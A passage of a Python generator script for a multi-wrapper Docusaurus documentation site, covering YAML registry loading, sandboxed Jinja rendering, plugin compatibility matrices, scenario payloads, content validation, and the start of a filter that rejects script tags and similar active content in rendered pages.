#!/usr/bin/env python3
"""
Generator for the multi-wrapper Docusaurus site.

Reads:
  content/pages.yaml      — the page tree (id, path, title, category, wrappers, parent,
                            template, contextProfile)
  content/failover.yaml   — the rich failover registry (params, errors, wrapperOnly, plugin groups)
  content/compatibility.yaml — plugin catalog + database/endpoint/cross-plugin matrices
  content/scenarios.yaml  — the scenario builder tree (axes, questions, rules, add-ons)
  content/templates/*.j2  — one Jinja template per page 'template'
  content/partials/*      — shared prose includes

Context profiles
-----------------
Which extra template context a page needs is declared IN CONTENT via the page's
optional `contextProfile` field (see CONTEXT_PROFILES below) — not hardcoded here.
A content author adding a new page picks a profile in pages.yaml; they never edit
this file. Recognized profiles:
  base      — (default) wrapper metadata + registry-wide helpers only.
  failover  — base + full parameter/error/wrapperOnly failover context.
  compatibility — base + plugin compatibility matrices (`compat`) reduced to the
              wrapper's own plugins, with per-wrapper overrides applied.
  scenarios — base + the scenario builder's mount info (`scn`). The tree itself
              is emitted as src/generated/scenarios-<wrapper>.json and consumed
              by the ConfigBuilder component, filtered to one wrapper.
  devguide  — base + per-wrapper dev-guide values (`dg`) and any appended
              wrapper-only section (`dg_only`).
If `contextProfile` is omitted, it is inferred for backward compatibility from
the template name (see infer_profile).

Writes (into site/):
  docs-<wrapper>/<path>.md          — one rendered page per (page, applicable wrapper)
  sidebars-<wrapper>.js             — sidebar tree for each wrapper (category -> pages)
  src/generated/manifest.json       — { pages: {id: {path, title, wrappers, parent}}, wrappers: [...] }

The manifest powers the custom WrapperSwitcher: given the current path + wrapper,
it finds the same page id in the target wrapper, or falls back to a
"not applicable" notice linking to the parent page.
"""

import json
import os
import re
import shutil
import sys

try:
    import yaml
    from jinja2 import FileSystemLoader
    from jinja2.sandbox import SandboxedEnvironment
    from markupsafe import Markup
    from markdown_it import MarkdownIt
    from mdit_py_plugins.footnote import footnote_plugin
    from jinja2.exceptions import TemplateError, UndefinedError
except ImportError:
    sys.exit("ERROR: missing deps. Run: pip install -r requirements.txt")

ROOT = os.path.dirname(os.path.abspath(__file__))
CONTENT = os.path.join(ROOT, "content")
SITE = os.path.join(ROOT, "site")
GENERATED = os.path.join(SITE, "src", "generated")

ENV = None

# Pages that must be MDX because they mount a React component. This list lives
# in code, not content/, so a content change cannot opt a page into MDX. Every
# other page is written as .md, which site/docusaurus.config.js parses as plain
# CommonMark (markdown.format: 'detect'), where {..}, import and export are text.
MDX_TEMPLATES = {"setup-by-scenario"}
# The only lines an MDX page may contain beyond Markdown (each matched whole).
_MDX_ALLOWED_LINES = [
    re.compile(r"import ConfigBuilder from '@site/src/components/ConfigBuilder';"),
    re.compile(r"import scenarioData from '@site/src/generated/scenarios-[a-z]+\.json';"),
    re.compile(r"<ConfigBuilder data=\{scenarioData\} />"),
]

def as_markup(value):
    if isinstance(value, str):
        return Markup(value)
    if isinstance(value, dict):
        return {k: as_markup(v) for k, v in value.items()}
    if isinstance(value, list):
        return [as_markup(v) for v in value]
    return value


def load(name):
    path = os.path.join(CONTENT, name)
    if not os.path.exists(path):
        die(f"content file not found: content/{name}")
    try:
        with open(path) as f:
            return as_markup(yaml.safe_load(f))
    except yaml.YAMLError as e:
        die(f"content/{name} is not valid YAML:\n  {e}")


def die(msg):
    """Abort with a friendly, actionable message (no Python traceback)."""
    sys.exit(f"ERROR: {msg}")


# ---------------------------------------------------------------------------
# Context profiles.
#
# A "profile" decides what EXTRA template context a page receives, on top of the
# base context every page gets. Pages select a profile via `contextProfile:` in
# pages.yaml, so adding a page type no longer requires editing this file — you
# add a template, reference an existing profile (or add one here once), and
# author the page in YAML.
#
# Each builder takes (page, wid, regs) and returns a dict merged into the ctx.
# `regs` is {"failover": <failover.yaml>, "devguide": <dev-guide.yaml>}.
# ---------------------------------------------------------------------------

def _profile_base(page, wid, regs):
    return {}


def _profile_failover(page, wid, regs):
    reg = regs["failover"]
    return {
        "params": reg["parameters"],
        "errors": reg["errors"],
        "wrapperOnly": reg.get("wrapperOnly", {}),
    }


def _profile_enhanced_failover(page, wid, regs):
    reg = regs["failover"]["enhanced"]
    return {
        "enhanced": reg,
        "params": reg["parameters"],
        "errors": reg.get("errors", regs["failover"]["errors"]),
        "wrapperOnly": reg.get("wrapperOnly", {}),
        # Snake-case list for the shared `{% for block in wrapper_only %}` render
        # loop (mirrors the plugins profile). Wrapper-specific appended prose.
        "wrapper_only": (reg.get("wrapperOnly", {}) or {}).get(wid, []),
        # Optional per-wrapper note about reconnection behavior when the wrapper
        # is used through a third-party provider (e.g. an ORM). Absent -> not rendered.
        "third_party_note": (reg.get("thirdPartyNote", {}) or {}).get(wid),
    }


def _resolve_cell(cell):
    """Normalize a matrix cell to {value, note, reason, note_ref} or None."""
    if cell is None:
        return None
    return {
        "value": bool(cell.get("value")),
        "note": cell.get("note") or "",
        "reason": cell.get("reason") or "",
        "note_ref": cell.get("noteRef") or "",
    }


# Placeholder in note text that is substituted with a wrapper's plugin code,
# e.g. "use the {plugin:gdbFailover} plugin" -> "use the `gdb_failover` plugin".
_PLUGIN_PLACEHOLDER = re.compile(r"\{plugin:([A-Za-z0-9_]+)\}")


def _substitute_plugin_codes(text, key_to_code, *, context):
    """Replace every {plugin:<key>} in `text` with the wrapper's backtick-wrapped
    plugin code. Hard error if a referenced key is not a plugin this wrapper has
    (a code for), so a typo or a note naming an absent plugin fails the build
    rather than emitting a broken placeholder."""

    def repl(match):
        key = match.group(1)
        code = key_to_code.get(key)
        if not code:
            die(
                f"note {context}: '{{plugin:{key}}}' references a plugin the "
                f"wrapper does not have (known keys: {', '.join(sorted(key_to_code)) or 'none'})."
            )
        return f"`{code}`"

    return _PLUGIN_PLACEHOLDER.sub(repl, text)


def _note_text(name, library, wid, key_to_code):
    """Resolve a named note from the library to final text for one wrapper.

    A note value is either a shared string (used verbatim by every wrapper) or a
    per-wrapper map with an optional `default` (resolved by `_scn_text`). After
    per-wrapper selection, any {plugin:<key>} placeholders are substituted with
    the wrapper's plugin code. Hard error on an unknown note name."""
    if name not in library:
        die(f"unknown note reference '{name}' (not defined in the notes library).")
    text = _scn_text(library[name], wid) or ""
    return _substitute_plugin_codes(text, key_to_code, context=f"'{name}'")


def _profile_compatibility(page, wid, regs):
    """Resolve the compatibility matrices down to a single wrapper's plugins.

    A wrapper only ever sees plugins it actually has: the catalog entry must
    declare a code for that wrapper. Per-wrapper `overrides` win over the
    shared matrix, so a wrapper whose implementation differs is not
    misdocumented.
    """
    reg = regs["compatibility"]
    overrides = reg.get("overrides", {}).get(wid, {}) or {}

    def catalog(entries):
        out = []
        for entry in entries:
            code = (entry.get("codes") or {}).get(wid)
            if not code:
                continue
            out.append(
                {
                    "key": entry["key"],
                    "code": code,
                    "page": entry.get("page"),
                    "deprecated": bool(entry.get("deprecated")),
                    "description": _scn_text(entry.get("description", ""), wid) or "",
                }
            )
        return out

    plugins = catalog(reg.get("plugins", []))
    universal = catalog(reg.get("universal", []))
    # The cross-plugin matrix considers every plugin the wrapper has, including
    # universal ones (which are compatible with everything).
    all_plugins = plugins + universal

    # Named note library (see `notes:` in compatibility.yaml). A note value is a
    # shared string, or a per-wrapper map; {plugin:<key>} placeholders in the text
    # are substituted with this wrapper's plugin code.
    note_library = dict(reg.get("notes", {}) or {})
    # Map every plugin the wrapper has (incl. universal) from abstract key -> code,
    # for {plugin:<key>} placeholder substitution in note text.
    key_to_code = {p["key"]: p["code"] for p in all_plugins}

    failover_reg = regs["failover"]
    auth_label = (failover_reg.get("pluginGroupLabels", {}) or {}).get("auth", "authentication")
    auth_group = ((failover_reg.get("wrappers", {}) or {}).get(wid, {}) or {}).get("pluginGroups", {}).get("auth", [])
    present_codes = {p["code"] for p in all_plugins}
    auth_codes = [c for c in auth_group if c in present_codes]
    if ENV is not None and auth_codes:
        excl = ENV.get_template("partials/plugin-exclusivity.md.j2").module
        note_library["oneAuthPlugin"] = excl.exclusivity_footnote(auth_label, auth_codes).strip()

    def note_text_for(*, reason="", note_ref="", literal=""):
        """Resolve final note text for one cell. Precedence: a library reference
        (reason key on a ❌ cell, or noteRef on any cell) wins over a literal
        `note`. Placeholders are substituted in the literal path too."""
        if reason:
            return _note_text(reason, note_library, wid, key_to_code)
        if note_ref:
            return _note_text(note_ref, note_library, wid, key_to_code)
        if literal:
            return _substitute_plugin_codes(literal, key_to_code, context="(inline note)")
        return ""

    def matrix(section, columns):
        """Build a plugin×column matrix. Any cell that carries a note or reason
        (compatible ✅ or incompatible ❌) gets a numbered footnote marker; cells
        that share a `reason`/`noteRef`/text share one footnote, numbered in
        reading order (row by row, column by column). Notes are never inline."""
        rows = {}
        source = reg.get(section, {}) or {}
        section_overrides = overrides.get(section, {}) or {}
        reason_to_marker = {}
        notes = []
        for plugin in plugins:
            cells = {}
            by_key = source.get(plugin["key"], {}) or {}
            for column in columns:
                cell = _resolve_cell(by_key.get(column))
                if cell:
                    cells[column] = cell
            for column, cell in (section_overrides.get(plugin["code"], {}) or {}).items():
                resolved = _resolve_cell(cell)
                if resolved:
                    cells[column] = resolved
            for column in columns:
                cell = cells.get(column)
                if not cell:
                    continue
                reason_key = cell.get("reason") or ""
                text = note_text_for(reason=reason_key, note_ref=cell["note_ref"], literal=cell["note"])
                if not text:
                    continue  # a plain ✅/❌ with no explanation
                dedup = reason_key or cell["note_ref"] or f"__note__:{text}"
                if dedup not in reason_to_marker:
                    reason_to_marker[dedup] = len(notes) + 1
                    notes.append({"n": reason_to_marker[dedup], "text": text})
                cell["marker"] = reason_to_marker[dedup]
            rows[plugin["code"]] = cells
        return rows, notes

    db_columns = reg.get("databaseTypeColumns", [])
    ep_columns = reg.get("endpointColumns", [])
    db_rows, db_notes = matrix("databaseTypes", db_columns)
    ep_rows, ep_notes = matrix("endpoints", ep_columns)

    # Cross-plugin data is triangular in the source; make it symmetric so the
    # template can look up any ordered pair.
    cross_source = reg.get("crossPlugins", {}) or {}
    symmetric = {}
    for row_key, columns in cross_source.items():
        for col_key, cell in (columns or {}).items():
            resolved = _resolve_cell(cell)
            if not resolved:
                continue
            symmetric.setdefault(row_key, {})[col_key] = resolved
            symmetric.setdefault(col_key, {})[row_key] = resolved

    universal_keys = {p["key"] for p in universal}
    cross = {}
    for row_key, row_code in key_to_code.items():
        cells = {}
        for col_key, col_code in key_to_code.items():
            if col_key == row_key:
                continue
            # A universal plugin is compatible with everything, with no note.
            if row_key in universal_keys or col_key in universal_keys:
                cell = symmetric.get(row_key, {}).get(col_key) or {"value": True, "note": ""}
            else:
                cell = symmetric.get(row_key, {}).get(col_key)
            if cell:
                cells[col_code] = cell
        cross[row_code] = cells

    # Cross-plugin page layout: one lower-triangular matrix over all plugins,
    # split into two tables by COLUMN GROUP so no pair is mirrored and none is
    # dropped. `order` is the canonical plugin order; a pair (row, col) is shown
    # only when the column comes strictly before the row in that order (lower
    # triangle), so a×b appears once and b×a never does.
    #
    # The matrix is split into tables by COLUMN GROUP, K columns per table, so it
    # stays readable for any number of plugins. For a column group starting at
    # index `i` (columns order[i:i+K]), the rows are order[i:] — every row that
    # can have a lower-triangle cell against one of those columns (rows above `i`
    # were already covered by an earlier group). This covers the whole triangle
    # exactly once regardless of plugin count.
    #
    # Every incompatible cell gets a footnote number assigned in reading order
    # (first table top-to-bottom, then the next), collected into `notes`. Cells
    # that resolve to the same reason share one footnote, as in the other matrices.
    CROSS_TABLE_COLUMNS = 4  # columns per cross-plugin table
    order = list(all_plugins)
    pos = {p["code"]: i for i, p in enumerate(order)}
    notes = []
    # Cells that resolve to the same note text share one footnote number, reused
    # across every table on the page (the auth-exclusivity note, for example,
    # applies to many pairs). Numbers are assigned in reading order.
    cross_marker_by_text = {}

    def build_table(columns, rows):
        out_rows = []
        for row in rows:
            cells = []
            for col in columns:
                if row["code"] == col["code"]:
                    state = "same"  # diagonal
                    cell = None
                elif pos[col["code"]] < pos[row["code"]]:
                    cell = cross.get(row["code"], {}).get(col["code"])
                    if cell is None:
                        state = "blank"
                    elif cell["value"]:
                        state = "ok"
                    else:
                        state = "no"
                else:
                    state = "blank"  # upper triangle
                    cell = None
                marker = None
                if state == "no":
                    text = note_text_for(
                        reason=cell.get("reason") or "",
                        note_ref=cell.get("note_ref") or "",
                        literal=cell.get("note") or "",
                    )
                    if text in cross_marker_by_text:
                        marker = cross_marker_by_text[text]
                    else:
                        marker = len(notes) + 1
                        cross_marker_by_text[text] = marker
                        notes.append({"n": marker, "text": text})
                cells.append({"state": state, "marker": marker})
            out_rows.append({"plugin": row, "cells": cells})
        return {"columns": columns, "rows": out_rows}

    # One table per column-group of K; rows start at the group's first column so
    # the lower triangle is covered exactly once.
    cross_tables = [
        build_table(order[i:i + CROSS_TABLE_COLUMNS], order[i:])
        for i in range(0, len(order), CROSS_TABLE_COLUMNS)
    ]

    return {
        "compat": {
            "plugins": plugins,
            "universal": universal,
            "db_columns": db_columns,
            "ep_columns": ep_columns,
            "db": db_rows,
            "ep": ep_rows,
            "db_notes": db_notes,
            "ep_notes": ep_notes,
            "ep_sections": (reg.get("endpointSections", {}) or {}).get(wid, []),
            "cross": cross,
            "cross_tables": cross_tables,
            "cross_notes": notes,
            "endpoint_reference": reg.get("endpointReference", []),
        }
    }


def _scn_text(value, wid):
    """Resolve a registry string that may be per-wrapper.

    A bare string is shared by every wrapper; a mapping is keyed by wrapper id
    with an optional `default`. This is what lets one question row carry
    wrapper-specific clarification without duplicating the question.
    """
    if isinstance(value, dict):
        return value.get(wid, value.get("default"))
    return value


def _scn_applies(node, wid):
    """A node with no `wrappers` key applies everywhere."""
    allowed = node.get("wrappers")
    return wid in allowed if allowed else True


def _scn_node(node, wid, text_keys=("label", "title", "body", "hint", "blocked", "caption", "help", "description")):
    """Copy a registry node for one wrapper: drop `wrappers`, resolve per-wrapper
    text, and recurse into `options`."""
    out = {}
    for key, value in node.items():
        if key == "wrappers":
            continue
        if key == "options":
            out["options"] = [
                _scn_node(opt, wid) for opt in value if _scn_applies(opt, wid)
            ]
        elif key in text_keys:
            resolved = _scn_text(value, wid)
            if resolved is not None:
                out[key] = resolved
        else:
            out[key] = value
    return out


def build_scenarios_payload(reg, wid):
    """Reduce the scenario registry to exactly one wrapper's tree.

    The component receives only what applies to this wrapper, so a wrapper's
    page can never ship another wrapper's plugin codes or vocabulary.
    """
    payload = {
        "wrapper": wid,
        "meta": (reg.get("wrappers", {}) or {}).get(wid, {}),
        "links": reg.get("links", {}),
        "snippets": reg.get("snippets", {}),
        "outcomes": reg.get("outcomes", {}),
        "alwaysTraps": reg.get("alwaysTraps", []),
        "labels": reg.get("labels", {}),
        "pluginRationale": reg.get("pluginRationale", {}),
        "rules": [r for r in reg.get("rules", []) if _scn_applies(r, wid)],
    }
    for section in ("axes", "questions", "addons"):
        payload[section] = [
            _scn_node(node, wid) for node in reg.get(section, []) if _scn_applies(node, wid)
        ]
    return payload


def _profile_scenarios(page, wid, regs):
    """Context for the scenario builder page.

    The page body is thin: it imports the generated per-wrapper JSON and mounts
    the component. Everything else lives in the registry.
    """
    reg = regs["scenarios"]
    return {
        "scn": {
            "wrapper_id": wid,
            "data_module": f"@site/src/generated/scenarios-{wid}.json",
            "question_count": len(
                [q for q in reg.get("questions", []) if _scn_applies(q, wid)]
            ),
            "addon_count": len(
                [a for a in reg.get("addons", []) if _scn_applies(a, wid)]
            ),
        }
    }


def _profile_devguide(page, wid, regs):
    reg = regs["devguide"]
    # wrapperOnly is keyed by the page's last path segment (the template name).
    page_key = page["path"].rsplit("/", 1)[-1]
    return {
        "dg": reg["wrappers"].get(wid, {}),
        "dg_only": reg.get("wrapperOnly", {}).get(page_key, {}).get(wid),
    }


def _profile_plugins(page, wid, regs):
    """Resolve one shared plugin page down to a single wrapper.

    The plugin entry is keyed by the page path's last segment (e.g.
    `iam-authentication`). Parameters are filtered to those available for this
    wrapper (a parameter is available unless its `availability` map says
    otherwise, and it must declare a `spellings` entry for the wrapper). The
    resolved entry is exposed to the template as `plugin`, with `params`,
    `wrapper_only`, and `type_names` broken out for convenience.
    """
    reg = regs["plugins"]
    page_key = page["path"].rsplit("/", 1)[-1]
    entry = (reg.get("plugins", {}) or {}).get(page_key)
    if entry is None:
        die(
            f'pages.yaml page "{page["id"]}": no plugin registry entry for '
            f'"{page_key}" in content/plugins.yaml (plugins: {page_key}:).'
        )

    def available(param):
        avail = param.get("availability")
        if avail is not None and not avail.get(wid, False):
            return False
        return wid in (param.get("spellings") or {})

    params = [p for p in entry.get("parameters", []) if available(p)]

    # Flatten per-wrapper scalar/collection fields so the template can read them
    # directly without indexing by wrapper id.
    def by_wrapper(field, default=None):
        value = entry.get(field)
        if isinstance(value, dict) and set(value) <= set(regs["plugins"].get("wrappers", {})):
            return value.get(wid, default)
        return value if value is not None else default

    # Prose fields are either one string shared by every wrapper or a mapping
    # keyed by wrapper id; `by_wrapper` resolves both (absent -> None).
    plugin = {
        "key": page_key,
        "code": (entry.get("code") or {}).get(wid),
        "availableSince": (entry.get("availableSince") or {}).get(wid),
        "pluginGroup": entry.get("pluginGroup"),
        "intro": by_wrapper("intro"),
        "note": by_wrapper("note"),
        "hostRequirement": by_wrapper("hostRequirement"),
        "secretData": by_wrapper("secretData"),
        "globalDatabases": by_wrapper("globalDatabases"),
        "authWarning": by_wrapper("authWarning"),
        "featureFlag": (entry.get("featureFlag") or {}).get(wid),
        "idpName": by_wrapper("idpName"),
        "modeTerms": by_wrapper("modeTerms"),
        "serverSideEnforcement": by_wrapper("serverSideEnforcement"),
        "hardening": by_wrapper("hardening"),
        "adminUtility": (entry.get("adminUtility") or {}).get(wid),
        "supported": by_wrapper("supported"),
        "enableSnippet": (entry.get("enableSnippet") or {}).get(wid),
        "monitoringPrefix": (entry.get("monitoringPrefix") or {}).get(wid),
        "monitoringSnippet": (entry.get("monitoringSnippet") or {}).get(wid),
        "configExamples": (entry.get("configExamples") or {}).get(wid, []),
        "parameters": params,
    }
    wrapper_only = (entry.get("wrapperOnly", {}) or {}).get(wid, [])
    prereq_count = (entry.get("prereqCount", {}) or {}).get(wid, 0)
    return {
        "plugin": plugin,
        "params": params,
        "type_names": reg.get("typeNames", {}),
        "prerequisites": wrapper_only[:prereq_count],
        "wrapper_only": wrapper_only[prereq_count:],
    }


def _profile_cluster_id(page, wid, regs):
    """Context for the Cluster ID shared configuration page.

    Exposes wrapper-specific parameter names, code examples, and wrapper-only sections.
    """
    reg = regs["cluster_id"]
    return {"cluster_id": reg}


def _profile_telemetry(page, wid, regs):
    """Context for the Telemetry shared configuration page.

    Exposes shared (wrapper-agnostic) prose plus wrapper-specific property
    spellings, backends, setup code, and metric names.
    """
    return {"telemetry": regs["telemetry"]}


CONTEXT_PROFILES = {
    "base": _profile_base,
    "failover": _profile_failover,
    "enhanced-failover": _profile_enhanced_failover,
    "compatibility": _profile_compatibility,
    "devguide": _profile_devguide,
    "plugins": _profile_plugins,
    "scenarios": _profile_scenarios,
    "cluster-id": _profile_cluster_id,
    "telemetry": _profile_telemetry,
}

# Templates that imply a profile when a page omits `contextProfile`. Kept only
# for backward compatibility; new pages should set `contextProfile` explicitly.
_TEMPLATE_PROFILE_DEFAULTS = {
    "failover": "failover",
    "architecture": "devguide",
    "service-container": "devguide",
    "pipelines": "devguide",
    "loadable-plugins": "devguide",
    "development-guide": "devguide",
    "integration-tests": "devguide",
}


def infer_profile(page):
    """Resolve a page's context profile: explicit `contextProfile` wins, else
    infer from the template name, else 'base'."""
    if page.get("contextProfile"):
        return page["contextProfile"]
    return _TEMPLATE_PROFILE_DEFAULTS.get(page["template"], "base")


def validate(pages_doc, regs):
    """Fail fast with friendly, specific messages instead of opaque Jinja/KeyErrors.

    Collects ALL problems and reports them together so a writer can fix them in
    one pass rather than one-error-at-a-time.
    """
    errors = []

    if not isinstance(pages_doc, dict):
        die("content/pages.yaml must be a mapping with `wrappers:` and `pages:` keys.")
    wrappers = pages_doc.get("wrappers")
    pages = pages_doc.get("pages")
    if not wrappers:
        errors.append("pages.yaml: missing or empty `wrappers:` mapping.")
    if not pages:
        errors.append("pages.yaml: missing or empty `pages:` list.")
    if errors:
        _report(errors)

    wrapper_ids = set(wrappers)
    ids = {}
    paths = {}
    required_fields = ("id", "path", "title", "template", "wrappers")

    for i, page in enumerate(pages):
        where = f"pages.yaml page #{i + 1}"
        pid = page.get("id")
        if pid:
            where = f'pages.yaml page "{pid}"'

        for field in required_fields:
            if field not in page or page[field] in (None, ""):
                errors.append(f'{where}: missing required field "{field}".')

        if pid:
            if pid in ids:
                errors.append(f'{where}: duplicate id "{pid}" (also on {ids[pid]}).')
            ids[pid] = where
        ppath = page.get("path")
        if ppath:
            if ppath in paths:
                errors.append(f'{where}: duplicate path "{ppath}" (also on {paths[ppath]}).')
            paths[ppath] = where

        # Template file must exist.
        tmpl = page.get("template")
        if tmpl:
            tmpl_path = os.path.join(CONTENT, "templates", f"{tmpl}.md.j2")
            if not os.path.exists(tmpl_path):
                errors.append(
                    f'{where}: template "{tmpl}" not found '
                    f'(expected content/templates/{tmpl}.md.j2).'
                )

        # contextProfile, if given, must be known.
        profile = page.get("contextProfile")
        if profile and profile not in CONTEXT_PROFILES:
            known = ", ".join(sorted(CONTEXT_PROFILES))
            errors.append(
                f'{where}: unknown contextProfile "{profile}". Known profiles: {known}.'
            )

        # Every listed wrapper must be a declared wrapper.
        for wid in page.get("wrappers") or []:
            if wid not in wrapper_ids:
                errors.append(
                    f'{where}: references unknown wrapper "{wid}". '
                    f'Declared wrappers: {", ".join(sorted(wrapper_ids))}.'
                )

    # Parent ids must resolve (second pass — needs the full id set).
    for i, page in enumerate(pages):
        parent = page.get("parent")
        if parent and parent not in ids:
            where = f'pages.yaml page "{page.get("id", i + 1)}"'
            errors.append(f'{where}: parent "{parent}" does not match any page id.')

    if errors:
        _report(errors)


def _report(errors):
    lines = "\n".join(f"  - {e}" for e in errors)
    die(f"content validation failed ({len(errors)} problem(s)):\n{lines}")


def main():
    pages_doc = load("pages.yaml")
    failover_reg = load("failover.yaml")
    devguide_reg = load("dev-guide.yaml")
    compatibility_reg = load("compatibility.yaml")
    plugins_reg = load("plugins.yaml")
    scenarios_reg = load("scenarios.yaml")
    cluster_id_reg = load("cluster-id.yaml")
    telemetry_reg = load("telemetry.yaml")
    regs = {
        "failover": failover_reg,
        "devguide": devguide_reg,
        "compatibility": compatibility_reg,
        "plugins": plugins_reg,
        "scenarios": scenarios_reg,
        "cluster_id": cluster_id_reg,
        "telemetry": telemetry_reg,
    }

    # Fail fast with friendly messages before rendering anything.
    validate(pages_doc, regs)
    check_docusaurus_markdown_format()

    wrappers = pages_doc["wrappers"]
    pages = pages_doc["pages"]

    env = SandboxedEnvironment(
        loader=FileSystemLoader(CONTENT),
        autoescape=True,
        keep_trailing_newline=True,
        trim_blocks=True,
        lstrip_blocks=True,
    )
    # Markup so autoescape does not turn `<`/`&` inside the code span into entities.
    env.filters["wrapcode"] = lambda v: Markup(f"`{v}`")
    global ENV
    ENV = env

    # Clean previous generated output.
    for wid in wrappers:
        d = os.path.join(SITE, f"docs-{wid}")
        if os.path.exists(d):
            shutil.rmtree(d)
    os.makedirs(GENERATED, exist_ok=True)

    manifest = {"wrappers": [], "pages": {}}
    for wid, wmeta in wrappers.items():
        entry = {"id": wid, "label": wmeta["label"], "fullLabel": wmeta["fullLabel"]}
        if wmeta.get("apiReference"):
            entry["apiReference"] = wmeta["apiReference"]
        manifest["wrappers"].append(entry)

    # Sidebar accumulation: per wrapper, ordered list of {category, id, path, title}
    sidebar_items = {wid: [] for wid in wrappers}

    # Map page id -> path so we can resolve `parent` (an id) to a path.
    id_to_path = {p["id"]: p["path"] for p in pages}

    # Collected by check_product_names as pages render; reported together.
    name_errors = []
    rendered_count = scenario_files = sidebar_files = 0

    for page in pages:
        pid = page["id"]
        page_path = page["path"]
        parent_id = page.get("parent")
        # Manifest is keyed by PATH (which equals the Docusaurus doc id).
        manifest["pages"][page_path] = {
            "path": page_path,
            "title": page["title"],
            "wrappers": page["wrappers"],
            "parentPath": id_to_path.get(parent_id) if parent_id else None,
            "category": page.get("category"),
        }

        for wid in page["wrappers"]:
            # Merge failover registry fields into the wrapper meta so templates
            # that need connectSnippet / pluginListParam / etc. have them.
            reg_wrapper = failover_reg["wrappers"].get(wid, {})
            merged_wrapper = {**wmeta_for(wrappers, wid), **reg_wrapper}

            # Base context every page gets.
            ctx = {
                "nav": build_nav(wid, pages, pages_doc.get("sectionBlurbs", {}) or {}),
                "doc_id": page_path,
                "page_title": page["title"],
                "wrapper_id": wid,
                "wrapper": merged_wrapper,
                # Registry-wide helpers every template may use.
                "type_names": failover_reg.get("typeNames", {}),
                "page": failover_reg.get("page", {}),
                "plugin_group_labels": failover_reg.get("pluginGroupLabels", {}),
            }

            # Profile-specific context, selected declaratively via the page's
            # `contextProfile` (see CONTEXT_PROFILES). No per-template branching.
            profile = infer_profile(page)
            ctx.update(as_markup(CONTEXT_PROFILES[profile](page, wid, regs)))

            template = env.get_template(f"templates/{page['template']}.md.j2")
            try:
                rendered = template.render(**ctx)
            except (UndefinedError, TemplateError) as e:
                die(
                    f'failed to render "{page["id"]}" ({page["template"]}.md.j2) '
                    f'for wrapper "{wid}":\n  {e}\n'
                    f'  Hint: a value expected by this template is missing for "{wid}". '
                    f'Check that wrapper\'s entry in the relevant registry '
                    f'(failover.yaml / dev-guide.yaml).'
                )

            check_product_names(wid, wrappers[wid], page["path"], rendered, name_errors)
            is_mdx = page["template"] in MDX_TEMPLATES
            check_active_content(wid, page["path"], rendered, name_errors, mdx=is_mdx)

            out_path = os.path.join(
                SITE, f"docs-{wid}", page["path"] + (".mdx" if is_mdx else ".md")
            )
            os.makedirs(os.path.dirname(out_path), exist_ok=True)
            with open(out_path, "w") as f:
                f.write(rendered)

            sidebar_items[wid].append(
                {
                    "category": page.get("category"),
                    "id": page_path,
                    "path": page_path,
                    "title": page["title"],
                }
            )
            rendered_count += 1

    if name_errors:
        _report(name_errors)

    # Write the scenario-builder payload for each wrapper that has a page using
    # the `scenarios` profile. Emitted per wrapper so the browser bundle for one
    # wrapper never contains another wrapper's options.
    scenario_wrappers = sorted(
        {
            wid
            for page in pages
            if infer_profile(page) == "scenarios"
            for wid in page["wrappers"]
        }
    )
    for wid in scenario_wrappers:
        payload = build_scenarios_payload(scenarios_reg, wid)
        out = os.path.join(GENERATED, f"scenarios-{wid}.json")
        with open(out, "w") as f:
            json.dump(payload, f, indent=2)
        scenario_files += 1

    # Write manifest.
    with open(os.path.join(GENERATED, "manifest.json"), "w") as f:
        json.dump(manifest, f, indent=2)
    print("  \u2713 site/src/generated/manifest.json")

    # Write per-wrapper sidebars.
    for wid in wrappers:
        write_sidebar(wid, sidebar_items[wid])
        sidebar_files += 1
    print(
        f"  \u2713 {rendered_count} pages, {scenario_files} scenario payloads, "
        f"{sidebar_files} sidebars"
    )


def wmeta_for(wrappers, wid):
    m = dict(wrappers[wid])
    m["id"] = wid
    return m


def doc_url(path):
    """The URL Docusaurus serves a doc at, which is not always its doc id.

    Docusaurus treats `folder/folder.md`, `folder/index.md` and `folder/README.md`
    as that folder's index page, so those docs are served at the folder URL. The
    sidebar and manifest key off the doc id, but a link in page text must use
    this.
    """
    parts = path.split("/")
    if len(parts) >= 2 and parts[-1] in (parts[-2], "index", "README"):
        return "/".join(parts[:-1])
    return path


def build_nav(wid, pages, blurbs):
    """The Overview page's "What's here" list, derived from the page tree.

    Mirrors sidebar order: top-level pages first, then categories in first-seen
    order. Deriving it means a new section or category cannot be forgotten here
    the way a hand-written list goes stale.
    """
    entries = []
    seen_categories = []
    for page in pages:
        if wid not in page["wrappers"]:
            continue
        category = page.get("category")
        if category is None:
            # The Overview never lists itself.
            if page["id"] == "overview":
                continue
            entries.append(
                {
                    "title": page["title"],
                    "path": doc_url(page["path"]),
                    "blurb": blurbs.get(page["id"], ""),
                }
            )
        elif category not in seen_categories:
            seen_categories.append(category)
            # A category links to its first page for this wrapper.
            entries.append(
                {
                    "title": category,
                    "path": doc_url(page["path"]),
                    "blurb": blurbs.get(category, ""),
                }
            )
    return entries


def check_product_names(wid, wmeta, page_path, rendered, errors):
    """Fail the build if rendered output uses a forbidden product-name variation.

    The wrapper name must always come from a registry field, never be assembled
    from the language label — that is exactly how "AWS Advanced Ruby Wrapper"
    once reached the Overview page. Declared per wrapper in pages.yaml via
    `canonicalName` and `forbiddenNames`.
    """
    for bad in wmeta.get("forbiddenNames") or []:
        if bad in rendered:
            line_no = next(
                (i + 1 for i, line in enumerate(rendered.splitlines()) if bad in line),
                0,
            )
            errors.append(
                f'docs-{wid}/{page_path}.md line {line_no}: found "{bad}", '
                f'which is not the product name. Use "{wmeta.get("canonicalName")}" '
                f"— take it from a registry field (for example wrapper.wrapperName) "
                f"rather than building it from wrapper.label."
            )


_FENCE = re.compile(
    r"^[ \t]*(`{3,}|~{3,})[^\n]*\n.*?^[ \t]*\1[`~]*[ \t]*$",
    re.DOTALL | re.MULTILINE,
)
_INLINE_CODE = re.compile(r"`[^`\n]*`")
_ACTIVE_CONTENT = [
    (re.compile(r"<\s*/?\s*(script|iframe|object|embed|style|link|meta|base|form)\b", re.I),
     "raw <script>/<iframe>/<object>/<embed>/<style>/<link>/<meta>/<base>/<form> tag"),
    (re.compile(r"\b(javascript|vbscript)\s*:|\bdata:[a-z]+/[a-z]", re.I), "javascript:/vbscript:/data: URL"),
    (re.compile(r"<[^>]*[\s/\"']on[a-z]+\s*=", re.I), "inline on*= event handler"),
    (re.compile(r"<[^>]*&(#|colon;|tab;|newline;)", re.I), "character reference inside a tag"),
    (re.compile(r"(?<![\\=])\{|(?<==)\{(?![A-Za-z_]\w*\})"), "MDX/JSX expression"),
    # The exact import lines an MDX page needs are blanked first (see
    # _MDX_ALLOWED_LINES); any other import/export, however spaced, is rejected.
